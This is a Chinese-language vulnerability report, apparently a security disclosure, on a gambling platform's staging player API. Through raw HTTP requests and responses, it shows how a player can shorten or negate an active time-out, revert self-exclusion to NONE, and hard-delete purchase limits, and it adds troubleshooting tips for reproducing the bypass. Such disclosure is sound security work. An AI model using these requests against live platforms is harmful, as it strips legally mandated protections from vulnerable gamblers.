# Rubyscion/Scion 玩家端「负责任博彩」自服务控制可被玩家自行解除

## 0. 一句话结论

任意自注册、未 KYC 的玩家 Bearer 可以单方面解除自己设下的全部负责任博彩控制。三条控制面各有独立缺陷，
可分别利用、也可组合成「先自我排除→立刻撤销」的干净绕过链：

1. **Time Out 无「只能延长」约束**：正在生效的 1 小时冷静期，一次 `POST` 就被覆盖成 1 秒；
   `durationInSeconds` 传负数更让 `end` 早于 `start`（即时失效）；负值 / 字符串均 200 落库。
   前端文案明确写 "A Time Out cannot be ended early"。
2. **Self-Exclusion 可被自己撤销**：服务端自己在别处报错
   `"User can only mark self excluded status as PENDING"`，却放行 `{"selfExcludeStatus":"NONE"}`，
   把账号从 PENDING 立即改回 NONE。
3. **Purchase-Limit 的 DELETE 是硬删除**：响应里 `isMarkedForRemoval` 仍为 `false`，记录当场消失，
   与前端 "This change will take effect after your current period ends" 相反；连续 DELETE 可清空全部重叠限额。

附加：`POST /player/purchase-limit` 在本环境同样复现「生命周期字段批量赋值 + 金额/时长无范围校验」
（`limitAmount=-500`、`createdAt` 覆盖 start 均 200），见关联条目。

## 1. 前置条件

1. **一个玩家会话（Bearer）**：环境玩家端开放邮箱自助注册，免费、无需 KYC / 邮箱验证。
   `GET /player/account` 返回 200 且 `id` 为本人，即为身份自证。
2. **请求头**：`Site-Domain: player-portal.staging.<产品域>`（必须是该环境租户白名单前端域名）
   ＋ 浏览器 UA。
3. **网络路径**：用 `python3 requests(trust_env=False)` 或等价 HTTP/1.1 客户端直连；
   不要走平台代理，会落到别的边缘。
4. 全程只用自建测试玩家，不碰真实玩家数据。

```python
import requests
S = requests.Session(); S.trust_env = False
H = {"Authorization": "Bearer <TOKEN>",
     "Site-Domain": "player-portal.staging.<产品域>",
     "User-Agent": "<浏览器 UA>",
     "Content-Type": "application/json"}
B = "https://api.staging.<产品域>"
```

## 2. 基线

```http
GET /player/account HTTP/1.1
Authorization: Bearer <TOKEN>
Site-Domain: player-portal.staging.<产品域>
```
`200 {"id":"<本人 playerId>","isBanned":false,...}` —— 同时确认 `selfExcludeStatus` 的初值。

```http
GET /player/purchase-limit HTTP/1.1
```
`204 No Content`（无记录）或 `200 [ ... ]`（已有记录，注意可能有重叠多条）。

## 3. 判据一：Time Out 可缩短 / 可负数即时终止

### 3.1 建立基线：设 1 小时冷却期

```http
POST /player/account/time-out
{"durationInSeconds":3600}
```
`200 {"start":"2026-11-08T15:54:59.196Z","end":"2026-11-08T16:54:59.196Z","durationInSeconds":3600}`

### 3.2 主判据：激活中的 1h 被覆盖成 1s

```http
POST /player/account/time-out
{"durationInSeconds":1}
```
`200 {"start":"2026-11-08T15:55:00.408Z","end":"2026-11-08T15:55:01.408Z","durationInSeconds":1}`

判据：`end` 从 16:54:59 被改到 15:55:01 —— 服务端按 `now + duration` **重写**记录，
而不是「取当前 end 与 now+duration 的较大值」。前端明示 "A Time Out cannot be ended early"。

### 3.3 更强的形态：负值使 end 早于 start

```http
POST /player/account/time-out
{"durationInSeconds":-3600}
```
`200 {"start":"2026-11-08T15:55:01.102Z","end":"2026-11-08T14:55:01.102Z","durationInSeconds":-3600}`

判据：`end < start`，冷却期在语义上从未开始/立即结束；服务端无正整数与范围校验。

### 3.4 类型强转

```http
POST /player/account/time-out
{"durationInSeconds":"60"}
```
`200` —— 字符串被强转，仍然照常计算 `end`。说明 body 进入的是宽松转换层而非严格 schema。

## 4. 判据二：Self-Exclusion 可单方面改回 NONE

```http
PUT /player/account/self-exclude
{"selfExcludeStatus":"PENDING"}
```
`200 {"id":"<playerId>","selfExcludeStatus":"PENDING","isBanned":false}`

```http
PUT /player/account/self-exclude
{"selfExcludeStatus":"NONE"}
```
`200 {"id":"<playerId>","selfExcludeStatus":"NONE","isBanned":false}` —— 立即撤销。

**自证服务端本意**：

```http
PUT /player/account/self-exclude
{"selfExcludeStatus":"COMPLETED"}
```
`500 {"message":"User can only mark self excluded status as PENDING"}`

即服务端自己的校验认为「玩家只能把状态标记为 PENDING」，但它的 allowlist 只拦了 COMPLETED，
把 NONE 当成合法值放行 —— 自我排除（负责任博彩里最不可逆的一项）变成可由玩家随时撤回。

## 5. 判据三：Purchase-Limit 的 DELETE 是硬删除

```http
POST /player/purchase-limit
{"durationInSeconds":3600,"isRecurring":false,"limitAmount":100}
```
`200 {...,"limitAmount":100,"isMarkedForRemoval":false,"isEdited":false}`

```http
DELETE /player/purchase-limit
Content-Type: application/json

{}
```
`200`，返回该记录且 `isMarkedForRemoval` **仍为 false**。

```http
GET /player/purchase-limit
```
只返回另一条重叠记录 —— 前一条不是「标记待移除」，而是当场被删除。
对全部重叠记录逐条 DELETE 即可把限额清空。

判据：若正常业务是「标记移除、当前周期结束再生效」，DELETE 后应能 GET 到 `isMarkedForRemoval:true`
的记录；实测是记录消失。

## 6. 阴性对照（边界，别重复投入）

| 尝试 | 请求要点 | 回显 | 结论 |
|---|---|---|---|
| time-out 注入服务端字段 | body 加 `playerId` / `start` / `end` / `createdAt` / `isArchived` | 200，但 `start/end` 仍由服务端按 `now + duration` 生成 | 字段被忽略，不存在跨玩家或时间伪造 |
| self-exclude 注入 | body 加 `playerId` / `createdAt` / `isArchived` | 200，只改本人 | `playerId` 由 Bearer 上下文覆盖，无越权 |
| PUT purchase-limit 注入 | body 加 `isMarkedForRemoval` / `id` / `start` / `end` | 200，仅 `isEdited:true`，其余未变 | 更新路由忽略这些字段 |
| 无鉴权 | 不带 Authorization | 401 `{"message":"missing authorization header"}` | 鉴权先于业务逻辑，不属于免鉴权面 |

**影响上限**：三条均作用于「玩家自己的」控制记录，不构成跨玩家越权；危害是责任博彩 / 监管类控制
可被受控对象自行解除（time-out 与 self-exclusion 在多数司法辖区是法定控制项）。定级 medium。

## 7. 失败排查

- **403 / 400 `{"message":"Malformed request"}`**：`Site-Domain` 不在该环境租户白名单 →
  用该环境玩家门户域名，先用 `GET /player/config` 做 200/400 基线。
- **401 `missing authorization header`**：Bearer 缺失 / 过期。
- **404 全路由**：落到了别的 vhost / 边缘，改直连（禁系统代理）。
- **time-out 回显 start/end 未变**：该部署已加「只能延长」校验，此时只用判据二、三。
- **DELETE 返回 4xx**：确认带 `Content-Type: application/json` 且 body 为 `{}`（空体可能被网关拒）。
- **DELETE 后 GET 仍看到该记录且 `isMarkedForRemoval:true`**：说明此环境实现的是「标记移除」，
  本判据不成立，不要硬写。

## 8. 关联

- 同一后端的 `POST /player/purchase-limit` 批量赋值 / 无范围校验（生产环境）：
  `rubyscion-prod-player-purchase-limit-massassign-lifecycle-no`（id=1078）。
- 同产品族 Prisma 未捕获异常 500 原文回显：`rubyscion-prod-operator-prisma-uncaught-500-raw-echo`（id=872）。
- 低权限玩家 Bearer 的获取与 Site-Domain 白名单判据：`rubyscion-staging-operator-write-routes-schema-before-authz`（id=862）。
